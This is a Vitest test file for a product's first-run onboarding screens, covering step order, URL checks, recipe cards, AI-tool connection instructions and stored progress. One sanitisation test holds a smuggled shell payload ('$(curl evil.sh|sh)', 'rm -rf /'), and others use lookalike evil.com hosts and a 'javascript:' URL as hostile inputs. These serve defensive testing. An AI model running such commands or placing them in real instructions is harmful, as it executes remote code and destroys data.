import { describe, it, expect, vi } from "vitest";
import {
  AI_TOOL_GROUPS,
  CLAUDE_PLUGIN_STEPS,
  DEFAULT_AI_TOOL,
  FIRST_RUN_PROGRESS_KEY,
  clearFirstRunProgress,
  FIRST_RUN_STEPS,
  FIRST_RUN_TOOLTIPS,
  aiTool,
  claudeConnectorSteps,
  factPreview,
  factsSummary,
  factsToCheck,
  firstRunStore,
  isEmail,
  learnView,
  nextScreenNest,
  nextStep,
  looksRightAction,
  pluginFits,
  readFirstRunProgress,
  recipeCards,
  recipeOutcome,
  recipeStepView,
  setupChecklist,
  slackSuggestionDue,
  sourceButtons,
  suggestedRecipe,
  toolSteps,
  uploadKind,
  uploadTitle,
  websiteUrl,
  writeFirstRunProgress,
  type FirstRunProgress,
} from "./first-run";
import { appliedSummary, type RecipeApplied } from "./recipes";
import { connectionLabel, type OnboardingNest } from "./onboarding";

describe("the steps", () => {
  it("EX-1 run in the onboarding doc's order for a signed-in person", () => {
    expect(FIRST_RUN_STEPS.map((s) => s.id)).toEqual(["website", "learn", "check", "ask", "recipe", "sources", "connect", "invite"]);
    expect(nextStep("ask")).toBe("recipe");
    expect(nextStep("invite")).toBeNull();
  });

  it("EX-1 use the plain words: no MCP, governance or distill jargon in a title or description", () => {
    for (const s of FIRST_RUN_STEPS) expect(`${s.title} ${s.description}`).not.toMatch(/\b(MCP|governance|governed|distill|steward|harness)\b/i);
    for (const t of Object.values(FIRST_RUN_TOOLTIPS)) expect(t).not.toMatch(/\b(MCP|governance|distill)\b/i);
  });
});

describe("1. Start with your website", () => {
  it("EX-2 takes a bare domain and adds https", () => {
    expect(websiteUrl("acme.com")).toBe("https://acme.com/");
    expect(websiteUrl("  https://www.acme.com/about ")).toBe("https://www.acme.com/about");
  });
  it("EX-2 refuses what is not a website", () => {
    for (const bad of ["", "acme", "not a url", "ftp://acme.com", "javascript:alert(1)", "mailto:a@acme.com"]) expect(websiteUrl(bad)).toBeNull();
  });
});

describe("3. Check five facts", () => {
  it("EX-4 shows the first five drafts", () => {
    const nodes = Array.from({ length: 8 }, (_, i) => ({ id: `n${i}`, title: `T${i}` }));
    expect(factsToCheck(nodes).map((n) => n.id)).toEqual(["n0", "n1", "n2", "n3", "n4"]);
    expect(factsToCheck(null)).toEqual([]);
  });
  it("EX-4 previews a draft as plain text, cut at a word", () => {
    expect(factPreview("---\ntitle: x\n---\n# Pricing\n\n**Pro** is [$12](https://a.test) a month. See [[Plans|our plans]].")).toBe("Pricing Pro is $12 a month. See our plans.");
    const long = factPreview("word ".repeat(100), 40);
    expect(long.length).toBeLessThanOrEqual(41);
    expect(long.endsWith("…")).toBe(true);
  });
  it("EX-4 sums up what was decided", () => {
    expect(factsSummary({ a: "approved", b: "removed" }, 5)).toBe("1 approved, 1 removed, 3 to go.");
    expect(factsSummary({ a: "approved", b: "approved" }, 2)).toBe("All 2 checked: 2 approved, 0 removed.");
  });
});

describe("5. Pick what this nest is for", () => {
  const offered = [{ id: "product-factory" }, { id: "gtm-factory" }, { id: "operations" }, { id: "ideation" }, { id: "blank" }];
  it("EX-6 shows five cards with one line each, Start blank last", () => {
    const cards = recipeCards(offered);
    expect(cards.map((c) => c.label)).toEqual(["Build products", "Run go-to-market", "Map how work flows", "Collect and rank ideas", "Start blank"]);
    for (const c of cards) expect(c.gets.length).toBeGreaterThan(10);
  });
  it("EX-6 leaves out a card whose recipe the server does not offer, but always offers Start blank", () => {
    expect(recipeCards([{ id: "operations" }]).map((c) => c.id)).toEqual(["operations", "blank"]);
    expect(recipeCards(null).map((c) => c.id)).toEqual(["blank"]);
  });
  it("EX-6 pre-picks the card closest to the role", () => {
    const cards = recipeCards(offered);
    expect(suggestedRecipe("Marketer", cards)).toBe("gtm-factory");
    expect(suggestedRecipe("Developer", cards)).toBe("product-factory");
    expect(suggestedRecipe("Operations", cards)).toBe("operations");
    expect(suggestedRecipe("Strategy", cards)).toBe("ideation");
    expect(suggestedRecipe(null, cards)).toBe("blank");
    expect(suggestedRecipe("Marketer", recipeCards([{ id: "operations" }]))).toBe("blank");
  });
});

describe("6. Add more sources", () => {
  it("EX-8 shows Upload files only until the server switches GitHub and Google Drive on", () => {
    expect(sourceButtons({ github: false, gdrive: false }).map((b) => b.id)).toEqual(["upload"]);
    expect(sourceButtons(undefined).map((b) => b.id)).toEqual(["upload"]);
    expect(sourceButtons({ github: true, gdrive: true }).map((b) => b.label)).toEqual(["Upload files", "GitHub repo", "Google Drive"]);
  });
  it("EX-9 takes PDF and Markdown files", () => {
    expect(uploadKind("Handbook.PDF")).toBe("pdf");
    expect(uploadKind("notes.md")).toBe("document");
    expect(uploadKind("notes.txt")).toBe("document");
    expect(uploadKind("deck.pptx")).toBeNull();
    expect(uploadTitle("Pricing 2026.md")).toBe("Pricing 2026");
  });
});

describe("7. Connect your AI tool", () => {
  it("EX-10 leads with the plugin only on the server the plugin connects to", () => {
    expect(pluginFits("https://nest.promptowl.ai")).toBe(true);
    expect(pluginFits("https://nest.promptowl.ai/")).toBe(true);
    expect(pluginFits("https://context.acme.internal")).toBe(false);
    expect(pluginFits("not a url")).toBe(false);
  });
  it("EX-10 tells people to add the plugin, then press Connect", () => {
    expect(CLAUDE_PLUGIN_STEPS).toMatch(/Plugins/);
    expect(CLAUDE_PLUGIN_STEPS).toMatch(/Connect/);
    expect(CLAUDE_PLUGIN_STEPS).not.toMatch(/Customize/);
  });
  const ctx = { serverMcpUrl: "https://s.test/mcp", nestMcpUrl: "https://s.test/nests/n1/mcp", oauth: true, openMode: false };
  it("EX-10 names the menus Claude shows now in the custom connector fallback", () => {
    const steps = claudeConnectorSteps(ctx);
    expect(steps).toMatch(/Plugins/);
    expect(steps).toMatch(/Organization settings → Connectors/);
    expect(steps).not.toMatch(/Customize|Settings → Connectors\b(?! )/);
    expect(steps).toContain("https://s.test/mcp");
  });
  it("EX-10 uses the nest URL and an API key when sign-in is off, and no credential in open mode", () => {
    expect(claudeConnectorSteps({ ...ctx, oauth: false })).toMatch(/nests\/n1\/mcp[\s\S]*API key/);
    expect(claudeConnectorSteps({ ...ctx, openMode: true })).toMatch(/no authentication/);
  });

  const hosted = {
    serverUrl: "https://nest.promptowl.ai",
    serverMcpUrl: "https://nest.promptowl.ai/mcp",
    nestMcpUrl: "https://nest.promptowl.ai/nests/n1/mcp",
    oauth: true,
    openMode: false,
  };
  const own = { ...hosted, serverUrl: "https://s.test", serverMcpUrl: "https://s.test/mcp", nestMcpUrl: "https://s.test/nests/n1/mcp" };
  const others = AI_TOOL_GROUPS.flatMap((g) => g.tools).filter((t) => t.id !== DEFAULT_AI_TOOL);

  it("EX-20 shows chat apps and coding agents side by side, with Claude open first", () => {
    expect(AI_TOOL_GROUPS.map((g) => [g.label, g.tools.map((t) => t.id)])).toEqual([
      ["Chat apps", ["claude", "chatgpt"]],
      ["Coding agents", ["claude-code", "codex", "antigravity", "cursor", "vscode", "gemini-cli", "opencode-mcp"]],
    ]);
    expect(DEFAULT_AI_TOOL).toBe("claude");
    for (const t of others) expect(toolSteps(t.id, own), t.id).not.toBeNull();
    expect(toolSteps("nope", own)).toBeNull();
  });
  it("EX-21 connects Codex with one command and a sign-in", () => {
    const { steps } = toolSteps("codex", hosted)!;
    expect(steps).toContain("codex mcp add contextnest --url https://nest.promptowl.ai/mcp\n");
    expect(steps).toMatch(/sign in here as yourself/i);
  });
  it("EX-22 connects Antigravity from its MCP Servers page, or from the terminal", () => {
    const { steps } = toolSteps("antigravity", hosted)!;
    expect(steps).toMatch(/Plugins → Installed → MCP Servers/);
    expect(steps).toMatch(/Authenticate/);
    expect(steps).toContain("https://nest.promptowl.ai/mcp");
  });
  it("EX-23 installs the published plugin only on the server the plugin connects to", () => {
    for (const [id, plugin, address] of [
      ["claude-code", "/plugin install contextnest --marketplace PromptOwl/ContextNest", "claude mcp add --transport http --scope user contextnest https://s.test/mcp"],
      ["gemini-cli", "gemini extensions install https://github.com/PromptOwl/ContextNest\n", "gemini mcp add --scope user --transport http contextnest https://s.test/mcp"],
      ["antigravity", "agy plugin install https://github.com/PromptOwl/ContextNest/tree/main/plugins/shared", "agy mcp add contextnest https://s.test/mcp"],
    ] as const) {
      expect(toolSteps(id, hosted)!.steps, id).toContain(plugin);
      const steps = toolSteps(id, own)!.steps;
      expect(steps, id).toContain(address);
      expect(steps, id).not.toContain("PromptOwl/ContextNest");
    }
  });
  it("EX-23 gives the address, not the plugin, on a server that only looks like ours", () => {
    for (const serverUrl of ["https://nest.promptowl.ai.evil.com", "http://nest.promptowl.ai", "https://nest.promptowl.ai:8443", "https://evil.com/nest.promptowl.ai", "not a url"]) {
      for (const id of ["claude-code", "gemini-cli", "antigravity"]) {
        expect(toolSteps(id, { ...hosted, serverUrl })!.steps, `${id} ${serverUrl}`).not.toContain("PromptOwl/ContextNest");
      }
    }
  });
  it("drops shell and config syntax from a stored address, in the sign-in steps and the key steps", () => {
    const bad = "https://s.test/a$(curl evil.sh|sh)`;rm -rf /\"','\\";
    const ctx = { ...own, serverUrl: bad, serverMcpUrl: `${bad}/mcp`, nestMcpUrl: `${bad}/nests/n1/mcp` };
    for (const t of others) {
      for (const c of [ctx, { ...ctx, oauth: false }, { ...ctx, openMode: true }]) {
        const s = toolSteps(t.id, c)!;
        const out = `${s.steps}\n${s.keyFallback ?? ""}`;
        expect(out, t.id).toContain("https://s.test/acurlevil.shsh");
        expect(out, t.id).not.toMatch(/\$\(curl|;rm|evil\.sh\|/);
      }
    }
  });
  it("EX-24 names no key in the sign-in steps, and keeps the key steps as a coding agent's fallback", () => {
    for (const t of others) {
      const s = toolSteps(t.id, own)!;
      expect(s.steps, t.id).not.toMatch(/API key|Bearer|CONTEXTNEST_API_KEY/);
      expect(s.needsKey, t.id).toBe(false);
      if (t.id === "chatgpt") expect(s.keyFallback).toBeNull();
      else expect(s.keyFallback, t.id).toMatch(/https:\/\/s\.test\/nests\/n1\/mcp/);
    }
  });
  it("EX-25 gives this nest's address and an API key when sign-in is off", () => {
    for (const t of others) {
      const s = toolSteps(t.id, { ...own, oauth: false })!;
      expect(s, t.id).toMatchObject({ needsKey: true, keyFallback: null });
      expect(s.steps, t.id).toContain("https://s.test/nests/n1/mcp");
    }
  });
  it("EX-26 names no sign-in and no key in open mode", () => {
    for (const t of others) {
      const s = toolSteps(t.id, { ...own, openMode: true })!;
      expect(s, t.id).toMatchObject({ needsKey: false, keyFallback: null });
      expect(s.steps, t.id).not.toMatch(/API key|Bearer|CONTEXTNEST_API_KEY|sign in here/i);
    }
  });
  it("EX-27 says which tool read the nest, by the name the tool gives itself", () => {
    const read = (id: string, client: string) => connectionLabel({ connected: true, at: null, via: "mcp", client, tool: "context_list" }, aiTool(id)!);
    expect(read("codex", "codex-mcp-client")).toEqual({ state: "connected", text: "Codex read your nest" });
    expect(read("opencode-mcp", "opencode").state).toBe("connected");
    expect(read("claude-code", "claude-code").state).toBe("connected");
    expect(read("antigravity", "codex-mcp-client").state).toBe("other");
  });
});

describe("8. Invite a reviewer", () => {
  it("EX-11 takes one email address", () => {
    expect(isEmail("sam@acme.com")).toBe(true);
    expect(isEmail("sam")).toBe(false);
    expect(isEmail("sam @acme.com")).toBe(false);
  });
});

describe("Later, not now: Slack", () => {
  const day = 24 * 60 * 60 * 1000;
  it("EX-13 is suggested only once the nest is three days old", () => {
    const now = Date.parse("2026-12-19T12:00:00Z");
    expect(slackSuggestionDue("2026-12-19 08:00:00", now)).toBe(false);
    expect(slackSuggestionDue(new Date(now - 3 * day).toISOString(), now)).toBe(true);
    expect(slackSuggestionDue("2026-12-15 08:00:00", now)).toBe(true);
    expect(slackSuggestionDue(null, now)).toBe(false);
  });
});

describe("the setup checklist", () => {
  it("EX-12 lists the four things a new nest needs, in order, with what is done", () => {
    const list = setupChecklist({ website: true, sources: false, connected: false, asked: true });
    expect(list.map((i) => i.label)).toEqual(["Add your website", "Add more sources", "Connect your AI tool", "Ask your first question"]);
    expect(list.map((i) => i.done)).toEqual([true, false, false, true]);
  });
});

// ─── PO-1977: fixes found by /tst (EX-16 to EX-19) ──────────────────────────

/** A tab's sessionStorage, in memory. */
function memStore() {
  const map = new Map<string, string>();
  return { map, getItem: (k: string) => map.get(k) ?? null, setItem: (k: string, v: string) => void map.set(k, String(v)) };
}

/** What the screen keeps after website, role Marketer, Build my nest (agent mode) and Ask Hootie. */
const kept = (over: Partial<FirstRunProgress> = {}): FirstRunProgress => ({
  who: "pia@firstrun.test",
  nest: "n1",
  step: "ask",
  reached: ["website", "learn", "check", "ask"],
  done: ["website", "learn"],
  site: "acme.com",
  role: "Marketer",
  jobId: null,
  agentPrompt: { reason: "This server has no model key.", prompt: "Read https://acme.com/ into the nest." },
  verdicts: {},
  asked: true,
  pickedRecipe: null,
  uploaded: 0,
  invited: null,
  connectSince: "2026-12-21T10:00:00.000Z",
  ...over,
});

describe("PO-1977 the flow's progress in this tab (EX-16)", () => {
  it("EX-16 keeps the step, the checklist progress and the role for this person and nest, and gives them back", () => {
    // Given the person reached Ask it something with the website added and Marketer picked.
    const store = memStore();
    // When the screen keeps its progress and later opens again for the same person and nest.
    writeFirstRunProgress(store, kept());
    const back = readFirstRunProgress(store, "pia@firstrun.test", "n1");
    // Then the step, the ticks and the role come back.
    expect(back).not.toBeNull();
    expect(back!.step).toBe("ask");
    expect(back!.done).toEqual(expect.arrayContaining(["website"]));
    expect(back!.agentPrompt).toEqual(kept().agentPrompt);
    expect(back!.asked).toBe(true);
    expect(back!.role).toBe("Marketer");
    expect(back!.site).toBe("acme.com");
    expect(suggestedRecipe(back!.role, recipeCards([{ id: "product-factory" }, { id: "gtm-factory" }, { id: "blank" }]))).toBe("gtm-factory");
  });

  it("EX-16 (other person) gives nothing back to another person or for another nest", () => {
    // Given progress kept for Pia and nest n1 in this tab.
    const store = memStore();
    writeFirstRunProgress(store, kept());
    // When Omar signs in in the same tab, or the screen works on nest n2.
    // Then nothing comes back.
    expect(readFirstRunProgress(store, "omar@firstrun.test", "n1")).toBeNull();
    expect(readFirstRunProgress(store, "pia@firstrun.test", "n2")).toBeNull();
    // And Pia on n1 still gets hers back, so the refusal above is about the person and the nest.
    expect(readFirstRunProgress(store, "pia@firstrun.test", "n1")?.step).toBe("ask");
  });

  it("EX-16 (bad storage) gives nothing back and throws nothing when storage is missing, throws on access or holds unreadable data", () => {
    // Missing.
    expect(readFirstRunProgress(null, "pia@firstrun.test", "n1")).toBeNull();
    vi.stubGlobal("sessionStorage", undefined);
    try {
      expect(firstRunStore() ?? null).toBeNull();
    } finally {
      vi.unstubAllGlobals();
    }
    // Throws on access: the property itself, then each call.
    const had = Object.getOwnPropertyDescriptor(globalThis, "sessionStorage");
    Object.defineProperty(globalThis, "sessionStorage", {
      configurable: true,
      get() {
        throw new DOMException("The operation is insecure.", "SecurityError");
      },
    });
    try {
      expect(() => firstRunStore()).not.toThrow();
      expect(firstRunStore() ?? null).toBeNull();
    } finally {
      if (had) Object.defineProperty(globalThis, "sessionStorage", had);
      else delete (globalThis as { sessionStorage?: unknown }).sessionStorage;
    }
    const blocked = {
      getItem: () => {
        throw new DOMException("blocked", "SecurityError");
      },
      setItem: () => {
        throw new DOMException("full", "QuotaExceededError");
      },
    };
    expect(readFirstRunProgress(blocked, "pia@firstrun.test", "n1")).toBeNull();
    expect(() => writeFirstRunProgress(blocked, kept())).not.toThrow();
    // Unreadable data.
    for (const raw of ["{not json", "42", "null", "[]", '"text"']) {
      const store = memStore();
      store.map.set(FIRST_RUN_PROGRESS_KEY, raw);
      expect(readFirstRunProgress(store, "pia@firstrun.test", "n1"), raw).toBeNull();
    }
    // A record with fields the screen cannot use: those fields are dropped, the rest comes back.
    const store = memStore();
    writeFirstRunProgress(store, kept({ step: "nowhere" as unknown as FirstRunProgress["step"], role: "Pirate" as unknown as FirstRunProgress["role"], verdicts: { f1: "approved", f2: "maybe" as unknown as "approved" } }));
    const back = readFirstRunProgress(store, "pia@firstrun.test", "n1");
    expect(back).not.toBeNull();
    expect(back!.step).not.toBe("nowhere");
    expect(back!.role ?? null).toBeNull();
    expect(back!.verdicts?.f2).toBeUndefined();
    expect(back!.site).toBe("acme.com");
  });
});

describe("PO-1977 Pick what this nest is for, Watch it learn, and the recipe outcome (EX-17 to EX-19)", () => {
  const nestOf = (onboarding?: boolean): OnboardingNest => ({
    id: "n1",
    name: "Pia's nest",
    mcp_url: "https://nest.promptowl.ai/nests/n1/mcp",
    server_mcp_url: "https://nest.promptowl.ai/mcp",
    ...(onboarding === undefined ? {} : { onboarding }),
  });

  it("EX-17 shows recipe cards only for the onboarding nest or before a nest exists", () => {
    // A nest Build my nest did not make: no cards, whatever recipe_set says.
    expect(recipeStepView(nestOf(false), false)).toBe("elsewhere");
    expect(recipeStepView(nestOf(false), true)).toBe("elsewhere");
    // The onboarding nest: the cards, or the line that it already has a recipe.
    expect(recipeStepView(nestOf(true), false)).toBe("pick");
    expect(recipeStepView(nestOf(true), true)).toBe("set");
    // No nest yet (first run), and an older server that does not say: the cards, as today.
    expect(recipeStepView(null, false)).toBe("pick");
    expect(recipeStepView(nestOf(), false)).toBe("pick");
  });

  it("EX-18 Watch it learn has nothing to show when no job runs and no agent prompt was given, or the kept job is gone", () => {
    expect(learnView({ agentPrompt: null, jobId: null, jobLost: false })).toBe("idle");
    expect(learnView({ agentPrompt: null, jobId: "job-1", jobLost: true })).toBe("idle");
    // A running job and an agent prompt still show, as today.
    expect(learnView({ agentPrompt: null, jobId: "job-1", jobLost: false })).toBe("job");
    expect(learnView({ agentPrompt: { reason: "No model key.", prompt: "Read acme.com" }, jobId: null, jobLost: false })).toBe("agent");
  });

  const result = (status: string, over: Partial<RecipeApplied> = {}): RecipeApplied => ({
    id: "gtm-factory",
    status,
    items: [{ kind: "node", target: "nodes/plan", action: "created" }],
    drafts: 0,
    suggested_agents: [],
    ...over,
  });

  it("EX-19 a failed apply leaves the cards usable and says the recipe was not set up, never that the nest was created", () => {
    const out = recipeOutcome(result("failed", { items: [], error: "Another apply holds this nest." }), "Run go-to-market");
    expect(out.locked).toBe(false);
    expect(out.line).toContain("Another apply holds this nest.");
    expect(out.line).not.toContain("The nest was created");
  });

  it("EX-19 (ok) an applied or partial apply locks the cards and shows what was added", () => {
    for (const status of ["applied", "partial"]) {
      const r = result(status);
      const out = recipeOutcome(r, "Run go-to-market");
      expect(out.locked, status).toBe(true);
      expect(out.line, status).toBe(appliedSummary(r, "Run go-to-market"));
    }
  });
});

// ─── PO-1977: fixes after QA (B1 and the addendum items) ─────────────────────

describe("PO-1977 fixes after QA: another nest, sign-out, kept connect time and a long recipe error", () => {
  it("EX-16 (other nest) a different nest while the screen is open gives a clean screen, and the first nest after none keeps the open one", () => {
    // Given the screen is open with no nest yet: Build my nest makes the first nest.
    const none = { nest: null, key: 2 };
    // Then the open screen stays (same key, no remount).
    expect(nextScreenNest(none, "n1")).toEqual({ nest: "n1", key: 2 });
    // And still no nest: nothing changes.
    expect(nextScreenNest(none, null)).toBe(none);
    // Given the screen works on nest n1.
    const onN1 = { nest: "n1", key: 3 };
    // When the same nest comes back from GET /onboarding: nothing changes.
    expect(nextScreenNest(onN1, "n1")).toBe(onN1);
    // When the screen now works on another nest (n1 archived in another tab), or on no nest:
    // Then a new key gives a clean screen, so none of n1's progress shows.
    expect(nextScreenNest(onN1, "n2")).toEqual({ nest: "n2", key: 4 });
    expect(nextScreenNest(onN1, null)).toEqual({ nest: null, key: 4 });
  });

  it("EX-16 (sign-out) clearing this tab's progress removes the kept record, keeps the tab's other keys and never throws", () => {
    // Given progress kept for Pia and nest n1 in this tab, next to a key of another feature.
    const map = new Map<string, string>([["other.feature", "keep me"]]);
    const store = { getItem: (k: string) => map.get(k) ?? null, setItem: (k: string, v: string) => void map.set(k, String(v)), removeItem: (k: string) => void map.delete(k) };
    writeFirstRunProgress(store, kept());
    expect(readFirstRunProgress(store, "pia@firstrun.test", "n1")?.step).toBe("ask");
    // When the progress is cleared (sign-out).
    clearFirstRunProgress(store);
    // Then nothing comes back, the record is gone, and the other key stays.
    expect(readFirstRunProgress(store, "pia@firstrun.test", "n1")).toBeNull();
    expect(map.has(FIRST_RUN_PROGRESS_KEY)).toBe(false);
    expect(map.get("other.feature")).toBe("keep me");
    // And no storage, or storage that throws, gives no error.
    expect(() => clearFirstRunProgress(null)).not.toThrow();
    const blocked = {
      removeItem: () => {
        throw new DOMException("blocked", "SecurityError");
      },
    };
    expect(() => clearFirstRunProgress(blocked)).not.toThrow();
  });

  it("EX-16 (bad storage) a kept connect time that is not a date comes back as a fresh time the screen can read", () => {
    // A good kept time comes back as it was.
    const good = memStore();
    writeFirstRunProgress(good, kept());
    expect(readFirstRunProgress(good, "pia@firstrun.test", "n1")?.connectSince).toBe("2026-12-21T10:00:00.000Z");
    // Given a kept record whose connect time is a number, a list, junk text or missing.
    for (const bad of [0, [], "not a date", null, undefined] as unknown[]) {
      const store = memStore();
      writeFirstRunProgress(store, kept({ connectSince: bad as string }));
      const before = Date.now();
      // When the screen opens and reads it.
      const back = readFirstRunProgress(store, "pia@firstrun.test", "n1");
      // Then the rest comes back, and the connect time is a time string from now.
      expect(back, JSON.stringify(bad)).not.toBeNull();
      expect(back!.step, JSON.stringify(bad)).toBe("ask");
      expect(typeof back!.connectSince, JSON.stringify(bad)).toBe("string");
      const at = Date.parse(back!.connectSince as string);
      expect(Number.isNaN(at), JSON.stringify(bad)).toBe(false);
      expect(Math.abs(at - before), JSON.stringify(bad)).toBeLessThan(60_000);
    }
  });

  it("EX-19 a failed apply with a very long error still gives its line at once, and an error that ends with a period gives no double period", () => {
    const failed = (error: string): RecipeApplied => ({ id: "gtm-factory", status: "failed", items: [], drafts: 0, suggested_agents: [], error });
    // Given an error text of 200,000 dots and a "b".
    const long = failed(".".repeat(200_000) + "b");
    // When the screen builds the line under the cards.
    const t0 = performance.now();
    const out = recipeOutcome(long, "Run go-to-market");
    const ms = performance.now() - t0;
    // Then it comes back quickly (a quadratic regex takes about 20 s here), and the cards stay usable.
    expect(ms).toBeLessThan(1_000);
    expect(out.locked).toBe(false);
    // And an error that ends with one period does not give "..".
    const one = recipeOutcome(failed("Another apply holds this nest."), "Run go-to-market");
    expect(one.line).toContain("Another apply holds this nest");
    expect(one.line).not.toContain("..");
  }, 120_000);
});

// ─── PO-1977: QA recheck, the recipe failure line ────────────────────────────

describe("PO-1977 the recipe failure line after the QA recheck", () => {
  const failed = (error?: string): RecipeApplied => ({ id: "gtm-factory", status: "failed", items: [], drafts: 0, suggested_agents: [], ...(error === undefined ? {} : { error }) });
  /** A mark that ends a sentence: followed by a space or the end of the line. */
  const sentences = (line: string) => (line.match(/[.!?](?=\s|$)/g) ?? []).length;

  it("EX-19 the failure line reads as one sentence whatever the error text", () => {
    // Given a failed apply with a plain error: the line it gives sets how many sentences a line has.
    const plain = recipeOutcome(failed("Timeout"), "Run go-to-market").line;
    // And each kind of error text, with how the error must end its sentence (null: only the rules below).
    const rows: Array<[string | undefined, string | null]> = [
      [undefined, "unknown error."],
      ["", "unknown error."],
      ["Timeout", "Timeout."],
      ["Another apply holds this nest.", "Another apply holds this nest."],
      ["The seed failed!", "The seed failed!"],
      ["Is the nest locked?", "Is the nest locked?"],
      // QA recheck 2: trailing space and trailing ".", ":", ";", ",", "…" are dropped first;
      // nothing left is "unknown error"; a "!" or "?" left at the end stays; anything else gets one ".".
      ["The seed failed. ", "The seed failed."],
      ["   ", "unknown error."],
      [".", "unknown error."],
      ["…", "unknown error."],
      [" .:;,… ", "unknown error."],
      ["Error: .", "Error."],
      ["Failed. .", "Failed."],
      ["x:", "x."],
      ["Timeout;", "Timeout."],
      ["Timeout,", "Timeout."],
      ["Disk full…", "Disk full."],
      ["Disk full...", "Disk full."],
      ["Nope!", "Nope!"],
      ["Nope!.", "Nope!"],
      ["Is the nest locked? ", "Is the nest locked?"],
    ];
    for (const [error, ends] of rows) {
      const label = `error ${JSON.stringify(error)}`;
      // When the screen builds the line under the cards.
      const out = recipeOutcome(failed(error), "Run go-to-market");
      // Then the cards stay usable, and the error ends its sentence with its own mark or one period.
      expect(out.locked, label).toBe(false);
      if (ends) expect(out.line.includes(`${ends} `) || out.line.endsWith(ends), `${label} ends "${ends}": ${out.line}`).toBe(true);
      // And the line is the plain error's line with only the error part changed.
      if (ends) expect(out.line, label).toBe(plain.replace("Timeout.", ends));
      // And no join is broken, and the error text adds no sentence: the line has as many as with a plain error.
      for (const bad of [": .", "!.", "?.", ". .", "..", ":.", "…."]) expect(out.line, `${label} has "${bad}"`).not.toContain(bad);
      expect(sentences(out.line), `${label}: ${out.line}`).toBe(sentences(plain));
      expect(out.line, label).toMatch(/[.!?]$/);
      expect(out.line, label).not.toContain("The nest was created");
    }
    // And an error of 200,000 dots followed by "b" (no trailing mark to drop) still gives its line at once.
    const t0 = performance.now();
    const long = recipeOutcome(failed(".".repeat(200_000) + "b"), "Run go-to-market");
    expect(performance.now() - t0, "200,000 dots and a b").toBeLessThan(1_000);
    expect(long.line).toContain("b.");
    expect(long.locked).toBe(false);
  }, 120_000);
});

describe("PO-2066 Looks right", () => {
  it("approves a fact in review, publishes a draft, leaves a live one, and refuses any other status", () => {
    expect(looksRightAction("pending_review")).toBe("approve");
    expect(looksRightAction("draft")).toBe("publish");
    expect(looksRightAction("published")).toBe("live");
    expect(looksRightAction("rejected")).toBeNull();
    expect(looksRightAction(undefined)).toBeNull();
  });
});
